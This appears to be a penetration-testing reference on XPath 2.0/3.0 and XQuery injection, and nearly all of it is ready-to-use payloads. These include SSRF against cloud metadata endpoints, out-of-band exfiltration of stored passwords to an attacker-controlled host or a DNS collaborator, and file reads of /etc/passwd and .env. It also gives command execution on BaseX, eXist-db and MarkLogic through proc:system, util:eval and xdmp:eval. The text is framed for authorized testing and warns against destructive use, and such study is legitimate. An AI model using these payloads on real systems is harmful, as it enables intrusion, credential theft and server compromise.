# XQuery & XPath 2.0/3.0 Advanced

Everything the modern engines add on top of XPath 1.0: SSRF, arbitrary file read,
out-of-band exfil, error-based leakage, and — on native XML databases — remote code
execution. This is where XPath injection stops being "read an XML file" and becomes a
server-compromise primitive. **Fingerprint the engine first** (`01` §3); none of this
works on a pure XPath 1.0 target. Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha
· `★` high-signal.

---

## 1. Why 2.0+/XQuery is a different game

XPath 1.0 selects nodes from *the one document being queried*. XPath 2.0/3.0 and XQuery
add functions that **reach outside** that document — fetch URLs, read files, enumerate
collections — plus `if/then/else`, `for`-loops, regex, and typed values. Native XML
databases (eXist-db, BaseX, MarkLogic, Sedna, Zorba) expose **extension modules** that
run shell commands, eval code, and touch the filesystem. An injection that would be a
read-only info leak on libxml2 is potential RCE on BaseX.

Engines that give you 2.0+/XQuery: **Saxon** (Java/.NET, HE/PE/EE), **BaseX**,
**eXist-db**, **MarkLogic**, **Sedna**, **Zorba**, and XSLT 2.0+ processors. PHP
`DOMXPath`, Python `lxml`, Nokogiri, .NET `XPathNavigator`, Jaxen → **1.0 only** (stay in
`03` §A–§F, `04`).

---

## 2. SSRF via `doc()` / `doc-available()` / `collection()`

The `doc()` family dereferences a URI. Attacker-controlled URI = full SSRF.

**▸ Internal service / port probe:**
```
' and doc-available('http://‹internal-host›:‹port›/') or '1'='1
```
`doc-available()` returns a boolean (no need for the response to be XML) — the clean SSRF
oracle. A true/false difference maps host:port reachability.

**▸ Cloud metadata ★:**
```
']|doc('http://169.254.169.254/latest/meta-data/iam/security-credentials/')|a['
' and contains(doc('http://169.254.169.254/latest/meta-data/'),'ami') or '1'='1
```
⚑ Many clouds require a header (IMDSv2 token, `Metadata: true`). `doc()` usually can't
set headers — IMDSv1 / GCP (`Metadata-Flavor` required → often blocked) vary. `doc()` on
GCP needs the header so it frequently fails; AWS IMDSv1 works.

**▸ Protocol reach.** `doc()` accepts `http`, `https`, `ftp`, `file` (engine-dependent).
`file://` → file read (`§4`); `ftp://` → another egress channel.

---

## 3. Out-of-band exfiltration (the fast blind path)

When nothing reflects but the engine can make requests, send the data *to you*. Far
faster than char-by-char blind.

**▸ Data in the URL ★★:**
```
']|doc(concat('http://‹YOUR-HOST›/x?p=',//user[1]/password))|a['
' and doc-available(concat('http://‹YOUR-HOST›/',//user[1]/password)) or '1'='1
```
Each request to your host carries a field value in the path/query — read it from your
access log / Collaborator / interactsh.

**▸ URL-safe encoding (3.0+):**
```
']|doc(concat('http://‹YOUR-HOST›/',encode-for-uri(//user[1]/password)))|a['
```
`encode-for-uri()` percent-encodes so quotes/spaces/slashes in the data don't break the
URL. On 2.0 without it, `translate()` out problem chars or chunk the value.

**▸ Whole-tree exfil in one shot:** serialize and ship the document.
```
']|doc(concat('http://‹YOUR-HOST›/?d=',encode-for-uri(string-join(//text(),'|'))))|a['
```
⚑ URL length limits — chunk long values with `substring()` offsets and a sequence index,
reassemble server-side (DNS label ≤63, FQDN ≤253 if you exfil via a DNS-only channel).

**▸ DNS-only exfil.** If HTTP egress is filtered but DNS resolves, point `doc()` at a
subdomain of your collaborator so the lookup itself carries the data:
```
' and doc-available(concat('http://',substring(//user[1]/password,1,20),'.‹ID›.oast.site/')) or '1'='1
```

---

## 4. Arbitrary file read

**▸ `unparsed-text()` — any text file ★★ (3.0+).** No XML well-formedness needed — reads
source, configs, keys, `/etc/passwd`:
```
']|unparsed-text('file:///etc/passwd')|a['
' and contains(unparsed-text('/etc/passwd'),'root:') or '1'='1
']|unparsed-text('file:///var/www/app/.env')|a['
']|unparsed-text('http://‹internal›/secret.txt')|a['      (also an SSRF+read combo)
```
`unparsed-text-lines('file:///...')` returns a sequence of lines — handy to index a
specific line blind.

**▸ `doc()` — well-formed XML files.** web.config, WEB-INF descriptors, XML data stores:
```
']|doc('file:///var/www/WEB-INF/web.xml')//*|a['
']|doc('file:///C:/inetpub/wwwroot/web.config')//*|a['
```
⚑ `doc()` fails on non-XML (parse error). Use `unparsed-text()` for arbitrary content.

**▸ `collection()` — directories/corpora.** Engine-specific URI syntax lets you list and
read many files:
```
']|collection('file:///etc/?select=*.conf;unparsed=yes')|a['     (Saxon-style collection URI)
```

**▸ EXPath File module (Saxon/BaseX) ★.** Where the `file:` module is available, richer
filesystem access than `doc()`:
```
file:read-text('/etc/passwd')
file:list('/var/www/')
```

---

## 5. Error-based leakage

Some stacks surface evaluated values in error output (PHP with `display_errors`, verbose
Java/Saxon traces, SOAP faults).

**▸ Force a typed/cast error carrying data (2.0+):**
```
' and ‹expr-returning-secret› cast as xs:int or '1'='1
' and number(//user[1]/password)=1/0 or '1'='1
```
The engine's error ("Cannot convert '‹secret›' to xs:integer", "FORG0001") can echo the
offending string.

**▸ XQuery static/dynamic error codes.** `XPST0003` (syntax), `XPTY0004` (type),
`FODC0002`/`FODC0005` (`doc()` can't retrieve — leaks the resolved URI, useful to confirm
`doc()` fired), `FOER0000` (explicit `error()`). A verbose target turns these into a
boolean/echo channel.

⚑ Error-based XPath is far less dependable than SQLi error-based — most production stacks
suppress XPath errors. Confirm the app echoes *any* XPath error (`03` §A7) before
investing.

---

## 6. XQuery injection on native XML databases (→ RCE)

When the backend is a native XML DB, your input lands in a server-side **XQuery**. You
can break out of the string, inject full FLWOR expressions, and — the prize — call the
engine's extension modules. Context G in `02`. **These are state-changing/RCE; use
read-only commands (`id`, version) on authorized targets only.**

**▸ BaseX — `proc:system` / `proc:execute` ★★ (command execution):**
```
'; import module namespace proc='http://basex.org/modules/proc'; proc:system('id')
' , proc:system('id') , '
```
BaseX also exposes `file:*`, `db:*`, `xquery:eval`, `http:send-request` (SSRF).

**▸ eXist-db — `util:eval` / `system:*` / `process:execute` ★★:**
```
', util:eval('system:get-version()'), '
', system:get-memory-free(), '
', util:binary-to-string(util:binary-doc('/db/system/config/...')), '      (read stored files)
```
`process:execute(('/bin/sh','-c','id'))` where the `process` module is enabled = RCE.

**▸ MarkLogic — `xdmp:*` ★★:**
```
', xdmp:document-get('/etc/passwd'), '
', xdmp:http-get('http://‹internal›/'), '                 (SSRF)
', xdmp:eval('xquery version "1.0-ml"; xdmp:document-get("file:///etc/passwd")'), '
```
MarkLogic's `xdmp` namespace is huge: `xdmp:document-get` (file read),
`xdmp:http-get/post` (SSRF), `xdmp:eval`/`xdmp:value` (dynamic eval), `xdmp:spawn`.

**▸ Generic FLWOR breakout ★.** Even without an RCE module, return the whole DB:
```
' return //* (: :)
'] return doc('http://‹YOUR-HOST›/')  (: exfil/SSRF :)
for $x in //user return concat($x/name,':',$x/password)
```

**▸ XQuery Update (destructive — note, don't run).** `insert`/`delete`/`replace` nodes,
`xmldb:store`/`xmldb:remove`. Report the capability; do not mutate live data.

---

## 7. XSLT adjacency

A reachable XSLT (esp. Saxon/Xalan) with a dynamic `select`/`test` is a 2.0+ engine *plus*
extension functions:
- Saxon/Xalan expose Java reflection extensions (`xalan:` / reflective `java.*`) →
  file read / command exec on misconfigured processors.
- `document()` (XSLT's `doc()` analogue) → SSRF/file read.
- See the `../xxe` skill where the XSLT also parses attacker XML.

---

## 8. Decision flow for a 2.0+/XQuery target

```
fingerprint 2.0+ (01 §3)
  ├─ native XML DB (BaseX/eXist/MarkLogic)? → §6 FLWOR + extension module (RCE/file/SSRF)
  ├─ outbound allowed?  → §3 OOB doc() exfil  +  §2 SSRF (metadata/internal)
  ├─ file read wanted?  → §4 unparsed-text() (any file) / doc() (XML) / file: module
  ├─ app echoes errors? → §5 error-based
  └─ all silent?        → §3 DNS-only exfil, or 04 §7 timing via dead doc()
```

> On client engagements: prove SSRF with a callout to your own host, prove file read with
> one non-sensitive file (or the first line of a sensitive one), prove RCE with `id`/
> version. Never run destructive XQuery Update or `proc:system`/`xdmp:spawn` payloads
> that change state against live systems.
